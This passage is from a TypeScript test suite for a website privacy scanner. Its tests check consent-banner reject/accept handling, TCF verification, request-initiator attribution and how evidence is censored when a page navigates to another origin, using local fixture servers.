          };
          document.getElementById("consent-banner").style.display = "none";
        };
      </script>
      <script src="/asset.js"></script>
      <div id="consent-banner" style="display:none">
        <button onclick="registerRejection()">Reject all</button>
      </div>
      <script>
        if (!rejected) document.getElementById("consent-banner").style.display = "block";
      </script>
      <p>fixture</p>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://consent-verify.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "reject-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    // The reload really happened upstream, and its traffic stayed out of v1.
    assert.equal(result.schemaVersion, 1);
    assert.equal(assetHits.length, 2);
    assert.equal(
      result.warnings.some((warning) => warning.includes("attempted one page reload to read the site's registered consent state")),
      true
    );
    assert.equal(result.consentInteraction?.clicked, true);

    // Exactly one recorded asset load (the reload's copy is excluded), and the
    // v1 wire counts agree with the staged phase-aware evidence.
    assert.equal(staged!.evidence.requests.filter((request) => request.url.endsWith("/asset.js")).length, 1);
    assert.equal(result.summary.totalRequests, staged!.evidence.requests.length);
    assert.deepEqual(
      staged!.measurement.phases.map((phase) => phase.kind),
      ["passive-load", "consent-interaction", "post-choice-reload", "active-probe"]
    );
    const consentPhaseId = staged!.measurement.phases.find((phase) => phase.kind === "consent-interaction")!.phaseId;
    const reloadPhaseId = staged!.measurement.phases.find((phase) => phase.kind === "post-choice-reload")!.phaseId;
    assert.equal(staged!.evidence.requests.some((request) => request.phaseId === reloadPhaseId), false);

    const consent = staged!.consent;
    assert.notEqual(consent, undefined);
    assert.equal(consent!.interactionAttempted, true);
    assert.equal(consent!.controlActivated, true);
    assert.equal(consent!.matchedText, "reject all");

    // Banner-visibility moments: visible before the click, gone after it and
    // after the reload, chronology strictly increasing.
    const moments = consent!.bannerTransition?.observations ?? [];
    assert.deepEqual(
      moments.map((entry) => [entry.moment, entry.phaseId, entry.visible]),
      [
        ["before-interaction", consentPhaseId, true],
        ["after-interaction", consentPhaseId, false],
        ["after-reload", reloadPhaseId, false]
      ]
    );
    assert.ok(moments[0].atMs < moments[1].atMs && moments[1].atMs < moments[2].atMs);

    // TCF alone proves the registered reject state in BOTH consent phases
    // when consent and legitimate-interest vectors are complete and false.
    // The normal OneTrust fallback remains recorded as unreadable; it neither
    // supplies nor weakens the TCF verification.
    assert.deepEqual(
      consent!.verificationObservations.map((observation) => [
        observation.phaseId,
        observation.method,
        observation.observed,
        observation.result.outcome
      ]),
      [
        [consentPhaseId, TCF_API_METHOD, "rejected-all", "read"],
        [consentPhaseId, "onetrust-cookie@2", null, "unreadable"],
        [reloadPhaseId, TCF_API_METHOD, "rejected-all", "read"],
        [reloadPhaseId, "onetrust-cookie@2", null, "unreadable"]
      ]
    );
    const sequences = consent!.verificationObservations.map((observation) => observation.result.sequence);
    assert.deepEqual([...sequences].sort((a, b) => a - b), sequences);
    assert.equal(new Set(sequences).size, sequences.length);

    // The clicked choice shows up as a consent-phase storage mutation.
    assert.equal(
      staged!.evidence.storageMutations.some(
        (mutation) => mutation.op === "added" && mutation.entry.key === "cmp-choice" && mutation.phaseId === consentPhaseId
      ),
      true
    );
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

/**
 * Request attribution through the scanner's own pipeline. The fixture in
 * lib/request-initiator-fixture.test.ts repeats the scanner's session setup by
 * hand, so only a real scan pins the scanner's wiring: every request the page
 * reports is counted, from before navigation and ahead of the recorder's
 * filters.
 *
 * The page and a dedicated worker both fetch /shared, which the session
 * observes once. The worker alone fetches /worker-only, and /reload-twin
 * during the passive load. After the reject-all click, the post-choice reload
 * runs the page's script again and it fetches /reload-twin: the session
 * observes that request while the log excludes the reload's traffic. So
 * /reload-twin has one row, the worker's, and one observation, the page's.
 * Only a count of every request the page reported refuses it; a count of the
 * recorded rows would credit the worker's row with main.js.
 */
test("a live scan withholds the initiator from every row of a URL whose requests it did not all observe", { timeout: 30_000 }, async () => {
  const hits = new Map<string, number>();
  const scripts: Record<string, string> = {
    "/main.js":
      `if (localStorage.getItem("cmp-choice") === "rejected") { fetch("/reload-twin"); }` +
      ` else { fetch("/shared"); fetch("/page-only"); new Worker("/worker.js"); }`,
    "/worker.js": `fetch("/shared"); fetch("/worker-only"); fetch("/reload-twin");`
  };
  const upstream = createServer((request, response) => {
    const pathname = request.url ?? "/";
    hits.set(pathname, (hits.get(pathname) ?? 0) + 1);
    if (Object.hasOwn(scripts, pathname)) {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(scripts[pathname]);
      return;
    }
    if (pathname !== "/") {
      response.writeHead(200, { "content-type": "text/plain" });
      response.end("ok");
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Request attribution fixture</title>
      <script>
        const rejected = localStorage.getItem("cmp-choice") === "rejected";
        window.registerRejection = () => {
          localStorage.setItem("cmp-choice", "rejected");
          document.getElementById("consent-banner").style.display = "none";
        };
      </script>
      <script src="/main.js"></script>
      <div id="consent-banner" style="display:none">
        <button onclick="registerRejection()">Reject all</button>
      </div>
      <script>
        if (!rejected) document.getElementById("consent-banner").style.display = "block";
      </script>
      <p>fixture</p>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://attribution.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "reject-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    // The visit really took the shape the assertions below assume: the reload
    // ran, and each shared URL was requested twice.
    assert.equal(result.consentInteraction?.clicked, true);
    assert.equal(staged!.measurement.phases.some((phase) => phase.kind === "post-choice-reload"), true);
    assert.equal(hits.get("/shared"), 2);
    assert.equal(hits.get("/reload-twin"), 2);

    const provenanceOf = (pathname: string) =>
      staged!.evidence.requests
        .filter((request) => new URL(request.url).pathname === pathname)
        .map((request) => request.provenance);
    // Every request for it was observed, so the join still claims it.
    assert.deepEqual(provenanceOf("/page-only"), [
      { initiatorUrl: "http://attribution.test/main.js", initiatorDomain: "attribution.test" }
    ]);
    // Two rows, one observation: neither row can be shown to be the observed one.
    assert.deepEqual(provenanceOf("/shared"), [undefined, undefined]);
    assert.deepEqual(provenanceOf("/worker-only"), [undefined]);
    assert.deepEqual(provenanceOf("/reload-twin"), [undefined]);
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

/**
 * Scan a reject-all fixture whose banner hides on click and whose one subframe
 * is empty, calling `onSubframeRead` before each consent-visibility read of the
 * subframe. The before-click read stops at the visible control in the top
 * document and never reaches the subframe, so read 1 is the after-click moment
 * and read 2 the after-reload one. With `tcf`, a TCF API reports the rejection
 * in both consent phases, which verifies the choice without any banner moment.
 */
async function scanPartialBannerReadFixture(
  tcf: boolean,
  onSubframeRead: (frame: Frame, read: number) => Promise<void>
) {
  let reads = 0;
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Partial banner read fixture</title>
      <script>
        const rejected = localStorage.getItem("cmp-choice") === "rejected";
        const tcData = {
          gdprApplies: true,
          eventStatus: rejected ? "tcloaded" : "cmpuishown",
          purpose: {
            consents: rejected ? { "1": false, "2": false } : {},
            legitimateInterests: rejected ? { "1": false, "2": false } : {}
          }
        };
        ${tcf ? "window.__tcfapi = (command, version, callback) => callback(tcData, true);" : ""}
        window.registerRejection = () => {
          localStorage.setItem("cmp-choice", "rejected");
          tcData.eventStatus = "useractioncomplete";
          tcData.purpose = {
            consents: { "1": false, "2": false },
            legitimateInterests: { "1": false, "2": false }
          };
          document.getElementById("consent-banner").style.display = "none";
        };
      </script>
      <div id="consent-banner" style="display:none">
        <button onclick="registerRejection()">Reject all</button>
      </div>
      <script>
        if (!rejected) document.getElementById("consent-banner").style.display = "block";
      </script>
      <iframe title="Unrelated embedded content"></iframe>
      <p>fixture</p>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const visit = await scanSiteWithMeasurement(
      {
        url: "http://partial-banner-read.example.com/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "reject-all"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        beforeConsentVisibilitySubframeEvaluationForTests: async (frame) => {
          reads += 1;
          await onSubframeRead(frame, reads);
        }
      }
    );
    const staged = visit.measurement;
    const consentPhaseId = staged.measurement.phases.find((phase) => phase.kind === "consent-interaction")!.phaseId;
    const reloadPhaseId = staged.measurement.phases.find((phase) => phase.kind === "post-choice-reload")!.phaseId;
    assert.equal(staged.consent!.controlActivated, true);
    assert.equal(staged.measurement.detectors["consent-banner"].status, "complete");
    // Neither path records consent coverage loss: a banner moment is weak
    // evidence the choice state can do without.
    assert.deepEqual(
      staged.measurement.qualityFacts.captureLoss.filter(
        (loss) => loss.family === "consent-verification" || loss.detail === "consent-banner"
      ),
      []
    );
    const report = buildRuntimeScanReportV2R2(visit, "public-api", {
      SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
    } as NodeJS.ProcessEnv);
    return {
      moments: (staged.consent!.bannerTransition?.observations ?? []).map(
        (entry) => [entry.moment, entry.phaseId, entry.visible] as const
      ),
      consentPhaseId,
      reloadPhaseId,
      report
    };
  } finally {
    delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
}

/**
 * Make Playwright's next evaluation of this still-attached frame reject, as it
 * does for a frame whose document is replaced mid-read.
 */
function rejectNextFrameEvaluation(frame: Frame): void {
  Object.defineProperty(frame, "evaluate", {
    configurable: true,
    writable: true,
    value: async () => {
      Reflect.deleteProperty(frame, "evaluate");
      throw new Error("Execution context was destroyed, most likely because of a navigation");
    }
  });
}

test("a banner moment read that could not read an attached frame is left out, and costs no verification coverage", { timeout: 30_000 }, async () => {
  // "Not visible" means every frame that could show a banner was searched. A
  // read that lost an attached frame cannot say that: the banner may sit in
  // the frame it could not read. Recorded anyway, the partial negative
  // completed a before-visible, after-not-visible transition and published a
  // weak signal of a registered choice. Left out, the missing after-click
  // moment derives unavailable, which already says the choice was not verified,
  // so the moment costs no consent-verification loss.
  const { moments, consentPhaseId, reloadPhaseId, report } = await scanPartialBannerReadFixture(false, async (frame, read) => {
    if (read !== 1) return;
    assert.equal(frame.isDetached(), false);
    rejectNextFrameEvaluation(frame);
  });
  assert.deepEqual(moments, [
    ["before-interaction", consentPhaseId, true],
    ["after-reload", reloadPhaseId, false]
  ]);
  assert.equal(report.run.evidence.consent?.choiceState, "unavailable");
  assert.equal(report.run.quality.byFamily["consent-verification"].outcome, "complete");
});

test("a lost banner moment leaves consent that strong reads verified uncensored", { timeout: 30_000 }, async () => {
  // Strong interpreter reads in the interaction and reload phases verify the
  // choice without any banner moment. A consent-verification loss for the lost
  // after-reload moment censored that family, withheld the consent-banner
  // claim and made every consent comparison including the run ineligible for
  // consent verification, over evidence the derivation never reads.
  const { moments, consentPhaseId, report } = await scanPartialBannerReadFixture(true, async (frame, read) => {
    if (read !== 2) return;
    assert.equal(frame.isDetached(), false);
    rejectNextFrameEvaluation(frame);
  });
  assert.deepEqual(moments, [
    ["before-interaction", consentPhaseId, true],
    ["after-interaction", consentPhaseId, false]
  ]);
  assert.equal(report.run.evidence.consent?.choiceState, "verified");
  assert.equal(report.run.quality.byFamily["consent-verification"].outcome, "complete");
  const claim = buildReportFacts(viewFromV2(toPublicScanReportR2(report), 2)).display.claims["consent-banner"];
  assert.equal(claim.blockers.includes("family-censored"), false);
});

test("a banner moment read that lost only a detached frame still records the banner as gone", { timeout: 30_000 }, async () => {
  // A frame that detached during the read displays nothing, so the read still
  // searched every frame that could show the banner. Counting it as unread
  // turned an ad frame rotating out during the read into a lost moment.
  let detachedSubframeObserved = false;
  const { moments, consentPhaseId, reloadPhaseId, report } = await scanPartialBannerReadFixture(false, async (frame, read) => {
    if (read !== 1) return;
    const frameElement = await frame.frameElement();
    try {
      await frameElement.evaluate((element) => element.parentNode?.removeChild(element));
      detachedSubframeObserved = frame.isDetached();
    } finally {
      await frameElement.dispose();
    }
  });
  assert.equal(detachedSubframeObserved, true);
  assert.deepEqual(moments, [
    ["before-interaction", consentPhaseId, true],
    ["after-interaction", consentPhaseId, false],
    ["after-reload", reloadPhaseId, false]
  ]);
  assert.equal(report.run.evidence.consent?.choiceState, "weak-signal");
});

test("a consent pair whose Accept click later leaves the site is not comparable", { timeout: 60_000 }, async () => {
  // The control hides its banner (so the probe records a click), then the page
  // navigates to another origin during the settle wait. The producer keeps the
  // accept arm's evidence at the pre-click boundary; the real producer output,
  // not a hand-written warning, must fail the comparison gate.
  const upstream = createServer((request, response) => {
    if (request.headers.host?.startsWith("account.consent-origin.com")) {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end("<!doctype html><title>Account</title><p>Elsewhere</p>");
      return;
    }
    if (request.url?.startsWith("/px")) {
      response.writeHead(204);
      response.end();
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Trusted consent origin</title>
      <div id="consent-banner">
        <button onclick="document.getElementById('consent-banner').remove(); setTimeout(() => { location.href = 'http://account.consent-origin.com/'; }, 600)">Accept all</button>
        <button onclick="document.getElementById('consent-banner').remove(); fetch('/px?reject=1')">Reject all</button>
      </div>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const scan = (consentMode: "accept-all" | "reject-all") =>
      scanSiteWithMeasurement(
        { url: "http://www.consent-origin.com/", device: "desktop", gpcEnabled: false, consentMode },
        {
          publicUrlAlreadyVerified: true,
          verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
          connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
          resolveCnameChain: async () => []
        }
      );
    const accept = redactScanResultV1((await scan("accept-all")).result).report;
    const reject = redactScanResultV1((await scan("reject-all")).result).report;

    assert.equal(accept.consentInteraction?.clicked, true, "the fixture must record the dispatch as a click");
    assert.equal(accept.warnings.includes(CONSENT_INTERACTION_LEFT_SUBJECT_WARNING), true);
    assert.equal(reject.warnings.includes(CONSENT_INTERACTION_LEFT_SUBJECT_WARNING), false);

    const pair = createConsentComparisonReport(accept, reject);
    const eligibility = comparisonEligibility(pair);
    assert.equal(eligibility.eligible, false);
    assert.equal(
      eligibility.reasons.some((reason) =>
        reason.startsWith(`The "${pair.runLabels?.baseline ?? "baseline"}" visit's consent interaction left the recorded site`)
      ),
      true,
      eligibility.reasons.join(" | ")
    );
    assert.equal(legacyComparisonDecision(pair).mode, "raw-only");
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a consent interaction that left the site withholds on v1 each claim r2 withholds for its dropped families", { timeout: 60_000 }, async () => {
  // When the click leaves the recorded site, r2 records dropped request,
  // cookie, storage and fingerprinting losses and a partial fingerprint
  // detector beside the consent line, so it withholds every claim on those
  // families. v1 carries only the line, and its readers used to read all four
  // as complete: third-party services, cookies and storage were allowed and
  // benchmarked over evidence that stops before the choice.
  const upstream = createServer((request, response) => {
    if (request.headers.host?.startsWith("account.consent-origin.com")) {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end("<!doctype html><title>Account</title><p>Elsewhere</p>");
      return;
    }
    if (request.url?.startsWith("/t.js")) {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end("void 0;");
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8", "set-cookie": "first=1; path=/" });
    response.end(`<!doctype html>
      <title>Trusted consent origin</title>
      <script src="http://tracker.example.net/t.js"></script>
      <script>localStorage.setItem("seen", "1");</script>
      <div id="consent-banner"><button onclick="location.href='http://account.consent-origin.com/'">Accept all</button></div>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const visit = await scanSiteWithMeasurement(
      { url: "http://www.consent-origin.com/", device: "desktop", gpcEnabled: false, consentMode: "accept-all" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [] }
    );
    const r2 = buildReportFacts(
      viewFromV2(
        toPublicScanReportR2(
          buildRuntimeScanReportV2R2(visit, "public-api", {
            SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
          } as NodeJS.ProcessEnv)
        ),
        2
      )
    ).display;
    const v1Report = redactScanResultV1(visit.result).report;
    const v1 = buildReportFacts(viewFromV1Report(v1Report)).display;
    assert.equal(v1Report.warnings.includes(CONSENT_INTERACTION_LEFT_SUBJECT_WARNING), true);
    assert.ok(v1Report.requests.some((request) => request.thirdParty), "the fixture must record third-party traffic");

    for (const family of ["requests", "cookies", "storage", "fingerprinting"] as const) {
      assert.equal(r2.evidence[family].state, "censored", family);
      assert.equal(v1.evidence[family].state, "censored", family);
    }
    // No claim r2 withholds may stand on v1. v1 also withholds claims whose
    // evidence it never recorded, which r2 may allow.
    for (const claim of Object.keys(r2.claims) as (keyof typeof r2.claims)[]) {
      if (!r2.claims[claim].allowed) assert.equal(v1.claims[claim].allowed, false, claim);
      if (!r2.claims[claim].benchmarkAllowed) assert.equal(v1.claims[claim].benchmarkAllowed, false, claim);
    }
    assert.equal(r2.claims["third-party-services"].allowed, false);
    assert.equal(r2.claims["session-recording-input-monitoring"].allowed, false);
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

/** The v1 display facts of one visit's scanner result, through the public sanitizer and reader. */
function v1ResultDisplayFacts(result: ScanResult) {
  return buildReportFacts(viewFromV1Report(redactScanResultV1(result).report)).display;
}

/** The display facts each wire publishes for one visit, through its own producer and reader. */
function bothWireDisplayFacts(visit: Awaited<ReturnType<typeof scanSiteWithMeasurement>>) {
  const r2 = buildReportFacts(
    viewFromV2(
      toPublicScanReportR2(
        buildRuntimeScanReportV2R2(visit, "public-api", {
          SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
        } as NodeJS.ProcessEnv)
      ),
      2
    )
  ).display;
  const v1Report = redactScanResultV1(visit.result).report;
  return { r2, v1: buildReportFacts(viewFromV1Report(v1Report)).display, v1Report };
}

/**
 * No claim r2 withholds may stand on v1. v1 also withholds claims whose
 * evidence it never recorded, which r2 may allow, so this runs one way.
 */
function assertV1WithholdsEachClaimR2Withholds(
  r2: ReturnType<typeof bothWireDisplayFacts>["r2"],
  v1: ReturnType<typeof bothWireDisplayFacts>["v1"]
): void {
  for (const claim of Object.keys(r2.claims) as (keyof typeof r2.claims)[]) {
    if (!r2.claims[claim].allowed) assert.equal(v1.claims[claim].allowed, false, claim);
    if (!r2.claims[claim].benchmarkAllowed) assert.equal(v1.claims[claim].benchmarkAllowed, false, claim);
  }
}

test("a page that left the site before its state was read withholds on v1 each claim r2 withholds for its dropped families", { timeout: 60_000 }, async () => {
  // With no consent interaction to blame, the scan keeps requests up to the
  // passive boundary and, in observe mode, no cookies or storage at all, and
  // r2 records dropped request, cookie, storage and fingerprinting losses and
  // a failed fingerprint detector. v1 carried only the probe's subject line,
  // which cannot carry families, so its readers read all four as complete:
  // third-party services were benchmarked, and no third-party cookies and no
  // storage keys stood over state the scanner never kept.
  const upstream = createServer((request, response) => {
    if (request.headers.host?.startsWith("elsewhere.state-origin.net")) {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end("<!doctype html><title>Elsewhere</title><p>Elsewhere</p>");
      return;
    }
    if (request.url?.startsWith("/t.js")) {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end("void 0;");
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8", "set-cookie": "first=1; path=/" });
    response.end(`<!doctype html>
      <title>State origin</title>
      <script src="http://tracker.example.net/t.js"></script>
      <script>localStorage.setItem("seen", "1");</script>
      <input id="field">`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  // r2 needs the consent-banner detector to have run; observe mode runs it
  // only as the flag-gated visibility read.
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    const visit = await scanSiteWithMeasurement(
      { url: "http://www.state-origin.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [],
        // The subject is frozen before this hook, so the page leaves the
        // recorded site after the load and before any state is read.
        beforePassiveShieldsBoundaryForTests: async (page) => {
          await Promise.all([
            page.waitForURL("http://elsewhere.state-origin.net/", { waitUntil: "commit" }),
            page.evaluate(() => {
              setTimeout(() => {
                location.href = "http://elsewhere.state-origin.net/";
              }, 0);
            })
          ]);
        } }
    );
    const { result, measurement } = visit;
    assert.ok(measurement);
    const passivePhase = measurement.measurement.phases.find((phase) => phase.kind === "passive-load");
    assert.ok(passivePhase);
    for (const family of ["requests", "cookies", "storage", "fingerprinting"] as const) {
      assert.ok(
        measurement.measurement.qualityFacts.captureLoss.some((loss) =>
          loss.family === family && loss.kind === "dropped" && loss.phaseId === passivePhase.phaseId && loss.detail === undefined
        ),
        family
      );
    }
    assert.equal(measurement.measurement.phases.some((phase) => phase.kind === "active-probe"), false);
    assert.equal(result.warnings.includes(ACTIVE_PROBE_SUBJECT_WARNING), true);
    assert.equal(result.warnings.filter((warning) => warning === PAGE_LEFT_SUBJECT_BEFORE_STATE_WARNING).length, 1);
    // No storage read ran, so r2 records no storage-snapshot loss and v1 no
    // storage-read line: the line above carries the storage family.
    assert.equal(
      measurement.measurement.qualityFacts.captureLoss.some((loss) => loss.detail === "storage-snapshot"),
      false
    );
    assert.equal(result.warnings.includes(STORAGE_SNAPSHOT_CAPTURE_LOSS_WARNING), false);

    const { r2, v1, v1Report } = bothWireDisplayFacts(visit);
    assert.equal(v1Report.warnings.includes(PAGE_LEFT_SUBJECT_BEFORE_STATE_WARNING), true);
    assert.ok(v1Report.requests.some((request) => request.thirdParty), "the fixture must record third-party traffic");
    for (const family of ["requests", "cookies", "storage", "fingerprinting"] as const) {
      assert.equal(r2.evidence[family].state, "censored", family);
      assert.equal(v1.evidence[family].state, "censored", family);
    }
    assertV1WithholdsEachClaimR2Withholds(r2, v1);
    for (const claim of ["third-party-services", "third-party-cookies", "storage-keys", "session-recording-input-monitoring"] as const) {
      assert.equal(r2.claims[claim].allowed, false, claim);
    }
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a page that left the site during its state reads records the same line and losses as one that left before them", { timeout: 60_000 }, async () => {
  // The subject check before the state reads passes, and a navigation lands
  // inside them, so the loss is recorded by the check after the last read,
  // the second of the two sites markPassiveStateSubjectLoss serves. A real
  // redirect during the title, cookie, storage, fingerprint, screenshot or
  // policy-link reads takes this path; without the line there, v1 would read
  // the four families r2 drops as complete.
  const upstream = createServer((request, response) => {
    if (request.headers.host?.startsWith("elsewhere.read-origin.net")) {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end("<!doctype html><title>Elsewhere</title><p>Elsewhere</p>");
      return;
    }
    if (request.url?.startsWith("/t.js")) {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end("void 0;");
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8", "set-cookie": "first=1; path=/" });
    response.end(`<!doctype html>
      <title>Read origin</title>
      <script src="http://tracker.example.net/t.js"></script>
      <script>localStorage.setItem("seen", "1");</script>
      <input id="field">`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  let leftDuringReads = false;
  try {
    const visit = await scanSiteWithMeasurement(
      { url: "http://www.read-origin.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      { publicUrlAlreadyVerified: true, verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"), resolveCnameChain: async () => [],
        duringSubjectStateReadsForTests: async (page) => {
          leftDuringReads = true;
          await Promise.all([
            page.waitForURL("http://elsewhere.read-origin.net/", { waitUntil: "commit" }),
            page.evaluate(() => {
              setTimeout(() => {
                location.href = "http://elsewhere.read-origin.net/";
              }, 0);
            })
          ]);
        } }
    );
    assert.equal(leftDuringReads, true, "the reads must have started on the subject");
    const { result, measurement } = visit;
    assert.ok(measurement);
    const passivePhase = measurement.measurement.phases.find((phase) => phase.kind === "passive-load");
    assert.ok(passivePhase);
    for (const family of ["requests", "cookies", "storage", "fingerprinting"] as const) {
      assert.ok(
        measurement.measurement.qualityFacts.captureLoss.some((loss) =>
          loss.family === family && loss.kind === "dropped" && loss.phaseId === passivePhase.phaseId && loss.detail === undefined
        ),
        family
      );
    }
    assert.equal(result.warnings.includes(ACTIVE_PROBE_SUBJECT_WARNING), true);
    assert.equal(result.warnings.filter((warning) => warning === PAGE_LEFT_SUBJECT_BEFORE_STATE_WARNING).length, 1);

    const { r2, v1, v1Report } = bothWireDisplayFacts(visit);
    assert.equal(v1Report.warnings.includes(PAGE_LEFT_SUBJECT_BEFORE_STATE_WARNING), true);
    assert.ok(v1Report.requests.some((request) => request.thirdParty), "the fixture must record third-party traffic");
    for (const family of ["requests", "cookies", "storage", "fingerprinting"] as const) {
      assert.equal(r2.evidence[family].state, "censored", family);
      assert.equal(v1.evidence[family].state, "censored", family);
    }
    assertV1WithholdsEachClaimR2Withholds(r2, v1);
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a consent click cannot promote a sibling origin into evidence or active-input scope", { timeout: 30_000 }, async () => {
  let siblingReceivedSyntheticInput = false;
  const upstream = createServer((request, response) => {
    if (request.headers.host?.startsWith("account.consent-origin.com")) {
      if (request.url === "/typed") {
        siblingReceivedSyntheticInput = true;
        response.writeHead(204);
        response.end();
        return;
      }
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html>
        <title>Sibling origin</title>
        <script>
          localStorage.setItem("sibling-origin-state", "must-not-be-retained");
          document.cookie = "sibling-origin-cookie=must-not-be-retained; path=/";
          addEventListener("input", () => fetch("/typed", { method: "POST" }));
        </script>
        <input type="text">`);
      return;
    }

    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Trusted consent origin</title>
      <div id="consent-banner"><button onclick="location.href='http://account.consent-origin.com/'">Accept all</button></div>`);
  });
